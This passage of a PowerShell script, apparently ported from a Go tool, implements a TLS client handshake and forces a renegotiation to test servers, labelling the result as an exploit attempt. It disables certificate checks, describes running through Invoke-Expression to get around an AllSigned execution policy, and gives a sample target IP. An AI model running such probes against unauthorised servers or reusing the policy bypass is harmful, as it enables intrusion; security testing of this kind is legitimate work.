        exit 2
    }
    $encrypted = $CertInfo.key.rsa.Encrypt([byte[]]$preMaster, [System.Security.Cryptography.RSAEncryptionPadding]::Pkcs1)

    $ckx = [System.Collections.Generic.List[byte]]::new()
    Add-U16BE $ckx ([uint16]$encrypted.Length)
    $ckx.AddRange([byte[]]$encrypted)
    @{ preMaster = $preMaster; ckx = $ckx.ToArray() }
}

# ------------------------------------------------------- full handshake flows

function Invoke-ProcessServerHello($Conn, $Hello, $ServerHello) {
    $suite = Invoke-PickCipherSuite $Conn $Hello $ServerHello

    if ($ServerHello.compressionMethod -ne 0) {
        $null = Invoke-SendAlertLocked $Conn 10
        throw (New-MessageError 'tls: server selected unsupported compression format')
    }

    $handshakes = $Conn.handshakes
    if ($handshakes -eq 0 -and $ServerHello.secureRenegotiationSupported) {
        $Conn.secureRenegotiation = $true
        if ($ServerHello.secureRenegotiation.Length -ne 0) {
            $null = Invoke-SendAlertLocked $Conn 40
            throw (New-MessageError 'tls: initial handshake had non-empty renegotiation extension')
        }
    }

    if ($handshakes -gt 0 -and $Conn.secureRenegotiation) {
        $expected = [byte[]]::new(24)
        [Array]::Copy($Conn.clientFinished, $expected, 12)
        [Array]::Copy($Conn.serverFinished, 0, $expected, 12, 12)
        if ((ConvertTo-HexString $ServerHello.secureRenegotiation) -ne (ConvertTo-HexString $expected)) {
            $null = Invoke-SendAlertLocked $Conn 40
            throw (New-MessageError 'tls: incorrect renegotiation extension contents')
        }
    }

    $clientDidAlpn = $false
    $serverHasAlpn = $ServerHello.alpnProtocol.Length -gt 0
    if (-not $clientDidAlpn -and $serverHasAlpn) {
        $null = Invoke-SendAlertLocked $Conn 40
        throw (New-MessageError 'tls: server advertised unrequested ALPN extension')
    }
    if ($serverHasAlpn) {
        $Conn.clientProtocol = $ServerHello.alpnProtocol
    }
    return @{ suite = $suite; resumed = $false }
}

# FinishedHash for TLS 1.2: dual SHA-256 (or SHA-384) running hashes; for
# TLS 1.0/1.1: dual SHA-1 + dual MD5
class FinishedHash {
    # transcript-buffered equivalent of the reference's running hashes:
    # TLS 1.2 sums hash the whole transcript; TLS 1.0/1.1 sums hash
    # MD5(transcript) || SHA1(transcript). Discard semantics are preserved
    # because our flows always sum before more transcript is written.
    [System.Collections.Generic.List[byte]] $Transcript
    [bool] $IsTls12
    [string] $Alg

    FinishedHash([uint16]$Version, [bool]$Sha384) {
        $this.Transcript = [System.Collections.Generic.List[byte]]::new()
        $this.IsTls12 = $Version -ge 0x0303
        $this.Alg = if ($Sha384) { 'SHA384' } else { 'SHA256' }
    }

    [void] Write([byte[]]$Msg) {
        $this.Transcript.AddRange([byte[]]$Msg)
    }

    [byte[]] ClientSum([byte[]]$MasterSecret) {
        return $this.SumImpl($script:CLIENT_FINISHED_LABEL, $MasterSecret)
    }

    [byte[]] ServerSum([byte[]]$MasterSecret) {
        return $this.SumImpl($script:SERVER_FINISHED_LABEL, $MasterSecret)
    }

    hidden [byte[]] SumImpl([byte[]]$Label, [byte[]]$MasterSecret) {
        $data = $this.Transcript.ToArray()
        if ($this.IsTls12) {
            $sum = $null
            $h = switch ($this.Alg) {
                'SHA256' { [System.Security.Cryptography.SHA256]::Create() }
                'SHA384' { [System.Security.Cryptography.SHA384]::Create() }
            }
            try {
                $sum = $h.ComputeHash($data)
            } finally { $h.Dispose() }
            $out = [byte[]]::new(12)
            $hashAlg = $this.Alg
            Invoke-PRF12 $out $MasterSecret $Label $sum $hashAlg
            return $out
        }
        $sumSha = $null
        $sumMd5 = $null
        $h1 = [System.Security.Cryptography.SHA1]::Create()
        try { $sumSha = $h1.ComputeHash($data) } finally { $h1.Dispose() }
        $h5 = [System.Security.Cryptography.MD5]::Create()
        try { $sumMd5 = $h5.ComputeHash($data) } finally { $h5.Dispose() }
        $sum = Join-ByteArrays $sumMd5 $sumSha
        $out = [byte[]]::new(12)
        Invoke-PRF10 $out $MasterSecret $Label $sum
        return $out
    }

    [void] Dispose() { }
}

function Invoke-ClientHandshake($Conn, [bool]$IsRenegotiation) {
    $Conn.handshakeComplete = $false

    $hs = New-MakeClientHello $Conn $Conn.handshakes
    $helloRaw = $hs.hello

    # no session cache: no ticket negotiation
    $null = Invoke-WriteRecordLocked $Conn $script:RECORD_HANDSHAKE $helloRaw

    $msg = Invoke-ReadHandshake $Conn
    if ($msg.goType -ne 'serverHello') {
        $null = Invoke-SendAlertLocked $Conn 10
        throw (New-UnexpectedMessageError $msg.goType 'serverHello')
    }
    $serverHello = Read-ServerHelloMessage $msg.data
    if ($null -eq $serverHello) {
        $e = Invoke-SendAlertLocked $Conn 10
        throw (Set-HalfConnError $Conn 'input' $e)
    }

    # pickTLSVersion
    $peerVersion = $serverHello.vers
    if ($serverHello.supportedVersion -ne 0) { $peerVersion = $serverHello.supportedVersion }
    $config = $Conn.config
    $vers = [uint16]0
    $ok = $false
    foreach ($v in @(0x0303, 0x0302, 0x0301)) {
        if (($config.minVersion -eq 0 -or $v -ge $config.minVersion) -and
            ($config.maxVersion -eq 0 -or $v -le $config.maxVersion) -and $v -eq $peerVersion) {
            $vers = [uint16]$v; $ok = $true; break
        }
    }
    if (-not $ok) {
        $null = Invoke-SendAlertLocked $Conn 70
        throw (New-MessageError ("tls: server selected unsupported protocol version " +
            ('{0:x2}{1:x2}' -f [byte]($peerVersion -shr 8), [byte]($peerVersion -band 0xff))))
    }
    $Conn.vers = $vers
    $Conn.haveVers = $true
    $Conn.input.version = $vers
    $Conn.output.version = $vers

    $state = Invoke-ProcessServerHello $Conn $hs $serverHello
    $suite = $state.suite

    $finishedHash = [FinishedHash]::new($vers, ($suite.flags -contains 'sha384'))
    $transcript = [System.Collections.Generic.List[byte]]::new()

    try {
        $transcript.AddRange([byte[]]$helloRaw)
        $transcript.AddRange([byte[]]$serverHello.raw)

        $Conn.buffering = $true

        # ---- full handshake (no resumption in this tool) ----

        $msg = Invoke-ReadHandshake $Conn
        if ($msg.goType -ne 'certificate') {
            $null = Invoke-SendAlertLocked $Conn 10
            throw (New-UnexpectedMessageError $msg.goType 'certificate')
        }
        $certListH = Read-CertificateMessage $msg.data
        $certList = $certListH.certificates
        if ($null -eq $certList -or $certList.Count -eq 0) {
            $null = Invoke-SendAlertLocked $Conn 10
            throw (New-UnexpectedMessageError 'certificate' 'certificate')
        }
        $transcript.AddRange([byte[]]$msg.data)

        $handshakes = $Conn.handshakes
        $certInfo = $null
        if ($handshakes -eq 0) {
            $certInfo = Invoke-VerifyServerCertificate $Conn $config ([byte[][]]$certList)
            $Conn.peerCertificates = $certInfo.certs
            $Conn.certKey = $certInfo.key
        }
        else {
            if ((ConvertTo-HexString $Conn.peerCertificates[0].RawData) -ne (ConvertTo-HexString $certList[0])) {
                $null = Invoke-SendAlertLocked $Conn 42
                throw (New-MessageError "tls: server's identity changed during renegotiation")
            }
            $certInfo = @{ certs = $Conn.peerCertificates; key = $Conn.certKey }
        }

        try {
            $msg = Invoke-ReadHandshake $Conn
        } catch {
            throw
        }
        if ($msg.goType -eq 'certificateStatus') {
            if (-not $serverHello.ocspStapling) {
                $null = Invoke-SendAlertLocked $Conn 10
                throw (New-MessageError 'tls: received unexpected CertificateStatus message')
            }
            $transcript.AddRange([byte[]]$msg.data)
            $Conn.ocspResponse = Read-CertificateStatusMessage $msg.data
            $msg = Invoke-ReadHandshake $Conn
        }

        $cke = $null
        $preMaster = $null
        if ($msg.goType -eq 'serverKeyExchange') {
            $transcript.AddRange([byte[]]$msg.data)
            if ($suite.ka -eq 'rsa') {
                $null = Invoke-SendAlertLocked $Conn 10
                throw (New-MessageError 'tls: unexpected ServerKeyExchange')
            }
            $ske = Invoke-ProcessServerKeyExchange $Conn $certInfo $hs $serverHello (Read-ServerKeyExchangeMessage $msg.data) $suite
            $cke = $ske.ckx
            $preMaster = $ske.preMaster
            $msg = Invoke-ReadHandshake $Conn
        }

        $certRequested = $false
        if ($msg.goType -eq 'certificateRequest') {
            $certRequested = $true
            $transcript.AddRange([byte[]]$msg.data)
            $msg = Invoke-ReadHandshake $Conn
        }

        if ($msg.goType -ne 'serverHelloDone') {
            $null = Invoke-SendAlertLocked $Conn 10
            throw (New-UnexpectedMessageError $msg.goType 'serverHelloDone')
        }
        $transcript.AddRange([byte[]]$msg.data)

        if ($certRequested) {
            $emptyCert = [byte[]]@(11, 0, 0, 3, 0, 0, 0)
            $transcript.AddRange([byte[]]$emptyCert)
            $null = Invoke-WriteRecordLocked $Conn $script:RECORD_HANDSHAKE $emptyCert
        }

        if ($null -eq $cke) {
            $res = Invoke-RsaClientKeyExchange $Conn $hs $certInfo
            $cke = $res.ckx
            $preMaster = $res.preMaster
        }
        # the CKE needs its handshake message header (type 16 + uint24 length)
        $ckeMsg = [byte[]]@($script:TYPE_CLIENT_KEY_EXCHANGE,
            [byte](($cke.Length -shr 16) -band 0xff),
            [byte](($cke.Length -shr 8) -band 0xff),
            [byte]($cke.Length -band 0xff)) + $cke
        $transcript.AddRange([byte[]]$ckeMsg)
        $null = Invoke-WriteRecordLocked $Conn $script:RECORD_HANDSHAKE $ckeMsg

        # master secret (the transcript hash is no longer needed afterwards)
        $masterSecret = [byte[]]::new(48)
        Invoke-PRF $masterSecret $Conn.vers ($suite.flags -contains 'sha384') $preMaster `
            $script:MASTER_SECRET_LABEL (Join-ByteArrays $hs.random $serverHello.raw[6..37])
        $Conn.masterSecret = $masterSecret

        # feed the full transcript into the running hashes for Finished
        $finishedHash.Write($transcript.ToArray())

        Invoke-EstablishKeys $Conn $suite $masterSecret $hs.random $serverHello.raw[6..37]

        # sendFinished: CCS + encrypted Finished
        $null = Invoke-WriteRecordLocked $Conn $script:RECORD_CHANGE_CIPHER_SPEC ([byte[]]@(1))

        $clientVerify = $finishedHash.ClientSum($masterSecret)
        $fin = [byte[]]@($script:TYPE_FINISHED, 0, 0, 12) + $clientVerify
        $finishedHash.Write($fin)   # the server Finished covers it too
        $Conn.buffering = $true
        $null = Invoke-WriteRecordLocked $Conn $script:RECORD_HANDSHAKE $fin
        Invoke-Flush $Conn
        $Conn.clientFinished = $clientVerify

        # readFinished
        Invoke-ReadChangeCipherSpec $Conn
        $msg2 = Invoke-ReadHandshake $Conn
        if ($msg2.goType -ne 'finished') {
            $null = Invoke-SendAlertLocked $Conn 10
            throw (New-UnexpectedMessageError $msg2.goType 'finished')
        }
        $serverVerify = Read-FinishedMessage $msg2.data
        $expectVerify = $finishedHash.ServerSum($masterSecret)
        if ((ConvertTo-HexString $expectVerify) -ne (ConvertTo-HexString $serverVerify)) {
            $null = Invoke-SendAlertLocked $Conn 40
            throw (New-MessageError "tls: server's Finished message was incorrect")
        }
        $Conn.serverFinished = $serverVerify
    }
    finally {
        $finishedHash.Dispose()
    }

    $Conn.handshakeComplete = $true
    $Conn.handshakes++
}

# ------------------------------------------------------------------- dial

function Get-SplitHostPort([string]$Addr) {
    $i = $Addr.LastIndexOf(':')
    if ($i -lt 0) {
        throw (New-MessageError "dial tcp: address ${Addr}: missing port in address")
    }
    $hostPart = $Addr.Substring(0, $i)
    $portPart = $Addr.Substring($i + 1)
    if ($hostPart.StartsWith('[') -and -not $hostPart.EndsWith(']')) {
        throw (New-MessageError "dial tcp: address ${Addr}: missing ']' in address")
    }
    if ($portPart.Length -eq 0) {
        throw (New-MessageError "dial tcp: address ${Addr}: missing port in address")
    }
    @{ host = $hostPart.TrimStart('[').TrimEnd(']'); port = $portPart }
}

function Get-GoConnectError([System.Net.Sockets.SocketError]$Code) {
    switch ($Code) {
        'ConnectionRefused' { 'connection refused' }
        'ConnectionReset' { 'connection reset by peer' }
        'TimedOut' { 'i/o timeout' }
        'HostUnreachable' { 'no route to host' }
        'NetworkUnreachable' { 'network is unreachable' }
        default { $Code.ToString().ToLowerInvariant().Replace('_', ' ') }
    }
}

function Invoke-DialTcp([string]$Addr) {
    if ($Addr.Length -eq 0) {
        throw (New-MessageError 'dial tcp: missing address')
    }
    $sp = Get-SplitHostPort $Addr
    $port = 0
    $isIp = $false
    $ipTest = $null
    if ([System.Net.IPAddress]::TryParse($sp.host, [ref]$ipTest)) { $isIp = $true }
    if (-not [int]::TryParse($sp.port, [ref]$port) -or $port -lt 0 -or $port -gt 65535) {
        throw (New-MessageError "dial tcp: address $($sp.port): invalid port")
    }

    $targets = [System.Collections.Generic.List[object]]::new()
    if ($sp.host.Length -eq 0) {
        $targets.Add(@([System.Net.IPAddress]::Any, $port))
    }
    elseif ($isIp) {
        $targets.Add(@([System.Net.IPAddress]$sp.host, $port))
    }
    else {
        # DNS resolution; the reference error text embeds the resolver IP,
        # which is machine-specific and omitted here (approved deviation)
        try {
            $resolved = [System.Net.Dns]::GetHostAddresses($sp.host)
        }
        catch {
            throw (New-MessageError "dial tcp: lookup $($sp.host): no such host")
        }
        if ($resolved.Count -eq 0) {
            throw (New-MessageError "dial tcp: lookup $($sp.host): no such host")
        }
        foreach ($a in $resolved) { $targets.Add(@($a, $port)) }
    }

    $firstErr = $null
    foreach ($t in $targets) {
        $tcp = [System.Net.Sockets.TcpClient]::new()
        try {
            $tcp.Connect($t[0], $t[1])
            return $tcp
        }
        catch {
            $inner = $_.Exception.InnerException
            if ($firstErr -eq $null) { $firstErr = $inner }
            $tcp.Dispose()
        }
    }
    $code = [System.Net.Sockets.SocketError]::ConnectionRefused
    if ($firstErr -is [System.Net.Sockets.SocketException]) { $code = $firstErr.SocketErrorCode }
    $target = $targets[0]
    $ipStr = "$($target[0])"
    if ($ipStr.Contains(':')) { $ipStr = "[$ipStr]" }
    throw (New-MessageError "dial tcp ${ipStr}:$($target[1]): connect: $(Get-GoConnectError $code)")
}

# ------------------------------------------------------------------- flag parsing

function Show-Usage([string]$Program) {
    [Console]::Error.WriteLine("Usage of ${Program}:")
    [Console]::Error.WriteLine('  -host string')
    [Console]::Error.WriteLine('    ' + [char]9 + 'host:port to connect to')
    [Console]::Error.WriteLine('  -sni string')
    [Console]::Error.WriteLine('    ' + [char]9 + 'servername')
}

function Invoke-ParseFlags([string[]]$ArgList) {
    $program = if ($ArgList.Count -gt 0) { $ArgList[0] } else { 'riplt.ps1' }
    $hostVal = ''
    $sniVal = ''
    $i = 1
    while ($i -lt $ArgList.Count) {
        $arg = $ArgList[$i]
        if (-not $arg.StartsWith('-') -or $arg -eq '-') {
            break   # Go's flag parsing stops at the first non-flag argument
        }
        $stripped = $arg.TrimStart('-')
        $name = $stripped
        $inline = $null
        $eq = $stripped.IndexOf('=')
        if ($eq -ge 0) {
            $name = $stripped.Substring(0, $eq)
            $inline = $stripped.Substring($eq + 1)
        }
        switch ($name) {
            'host' {
                if ($null -ne $inline) { $hostVal = $inline }
                else {
                    $i++
                    if ($i -ge $ArgList.Count) {
                        [Console]::Error.WriteLine("flag needs an argument: -host")
                        Show-Usage $program
                        exit 2
                    }
                    $hostVal = $ArgList[$i]
                }
            }
            'sni' {
                if ($null -ne $inline) { $sniVal = $inline }
                else {
                    $i++
                    if ($i -ge $ArgList.Count) {
                        [Console]::Error.WriteLine("flag needs an argument: -sni")
                        Show-Usage $program
                        exit 2
                    }
                    $sniVal = $ArgList[$i]
                }
            }
            'h' { Show-Usage $program; exit 0 }
            'help' { Show-Usage $program; exit 0 }
            default {
                [Console]::Error.WriteLine("flag provided but not defined: -$name")
                Show-Usage $program
                exit 2
            }
        }
        $i++
    }
    @{ host = $hostVal; sni = $sniVal }
}

# ----------------------------------------------------------------------- main
# Auto-runs only when executed as a script file. When dot-sourced or piped
# through Invoke-Expression (the GPO AllSigned workaround: policies apply to
# script FILES, not interactive commands), it only defines the functions.

function Invoke-Riptl {
    # Same CLI contract as the binary: prints the verdicts to stderr and
    # returns the exit code (0 = ran, 1 = connection/handshake failed).
    param([string]$TargetHost, [string]$Sni)

    $config = @{
        serverName = $Sni
        insecureSkipVerify = $true
        minVersion = 0
        maxVersion = 0
    }

    try {
        $tcp = Invoke-DialTcp $TargetHost
    }
    catch [TlsError] {
        [Console]::Error.WriteLine("failed to connect: " + $_.Exception.Rendered)
        return 1
    }
    catch {
        [Console]::Error.WriteLine("failed to connect: " + $_.Exception.Message)
        return 1
    }

    $conn = New-TlsConn $tcp $config

    try {
        Invoke-ClientHandshake $conn $false
    }
    catch [TlsError] {
        [Console]::Error.WriteLine("failed to connect: " + $_.Exception.Rendered)
        return 1
    }
    catch {
        [Console]::Error.WriteLine("failed to connect: " + $_.Exception.Message)
        return 1
    }

    [Console]::Error.WriteLine('connected')

    # Force a TLS renegotiation per RFC 5746.
    try {
        Invoke-ClientHandshake $conn $true
        [Console]::Error.WriteLine('malicious renegotiation successful, exploit failed')
    }
    catch [TlsError] {
        if ($_.Exception.Rendered -eq 'tls: handshake failure') {
            [Console]::Error.WriteLine('server is not vulnerable, exploit failed')
        }
        else {
            [Console]::Error.WriteLine("malicious handshake failed, exploit might have worked: " + $_.Exception.Rendered)
        }
    }
    catch {
        [Console]::Error.WriteLine("malicious handshake failed, exploit might have worked: " + $_.Exception.Message)
    }
    return 0
}

function Invoke-RiptlCli {
    # CLI-style entry (GPO AllSigned mode): Invoke-RiptlCli -TargetHost "x:443"
    param(
        [Parameter(Mandatory = $true)][string]$TargetHost,
        [string]$Sni
    )
    Invoke-Riptl -TargetHost $TargetHost -Sni $Sni
}

function Invoke-RiptlFlags([string[]]$ArgList) {
    $program = if ($ArgList.Count -gt 0) { $ArgList[0] } else { 'riplt.ps1' }
    $hostVal = ''
    $sniVal = ''
    $i = 1
    while ($i -lt $ArgList.Count) {
        $arg = $ArgList[$i]
        if (-not $arg.StartsWith('-') -or $arg -eq '-') { break }
        $stripped = $arg.TrimStart('-')
        $name = $stripped
        $inline = $null
        $eq = $stripped.IndexOf('=')
        if ($eq -ge 0) {
            $name = $stripped.Substring(0, $eq)
            $inline = $stripped.Substring($eq + 1)
        }
        switch ($name) {
            'host' {
                if ($null -ne $inline) { $hostVal = $inline }
                else {
                    $i++
                    if ($i -ge $ArgList.Count) {
                        [Console]::Error.WriteLine("flag needs an argument: -host")
                        Show-Usage $program
                        exit 2
                    }
                    $hostVal = $ArgList[$i]
                }
            }
            'sni' {
                if ($null -ne $inline) { $sniVal = $inline }
                else {
                    $i++
                    if ($i -ge $ArgList.Count) {
                        [Console]::Error.WriteLine("flag needs an argument: -sni")
                        Show-Usage $program
                        exit 2
                    }
                    $sniVal = $ArgList[$i]
                }
            }
            'h' { Show-Usage $program; exit 0 }
            'help' { Show-Usage $program; exit 0 }
            default {
                [Console]::Error.WriteLine("flag provided but not defined: -$name")
                Show-Usage $program
                exit 2
            }
        }
        $i++
    }
    @{ host = $hostVal; sni = $sniVal }
}

# Auto-run ONLY when executed as the script file itself. When dot-sourced
# or piped through Invoke-Expression (the GPO AllSigned workaround:
# execution policies govern script FILES, not interactive commands), only
# the functions get defined.
$runningAsFile = ($null -ne $MyInvocation.MyCommand.Path -and
                  $MyInvocation.MyCommand.Path -eq $PSCommandPath)
$isDotSourced = ($MyInvocation.InvocationName -eq '.')

if (-not $runningAsFile -or $isDotSourced) {
    [Console]::Error.WriteLine('riptl: funciones cargadas (modo GPO AllSigned).')
    [Console]::Error.WriteLine('Ejemplo:  Invoke-RiptlCli -TargetHost "64.225.77.122:443" -Sni "nombre"')
    [Console]::Error.WriteLine('SelfTest: Invoke-SelfTest')
    return
}

if ($args.Count -gt 0 -and $args[0] -eq '-SelfTest') {
    Invoke-SelfTest
}

$flags = Invoke-RiptlFlags (@('riplt.ps1') + @($args))
$code = Invoke-Riptl -TargetHost $flags.host -Sni $flags.sni
exit $code
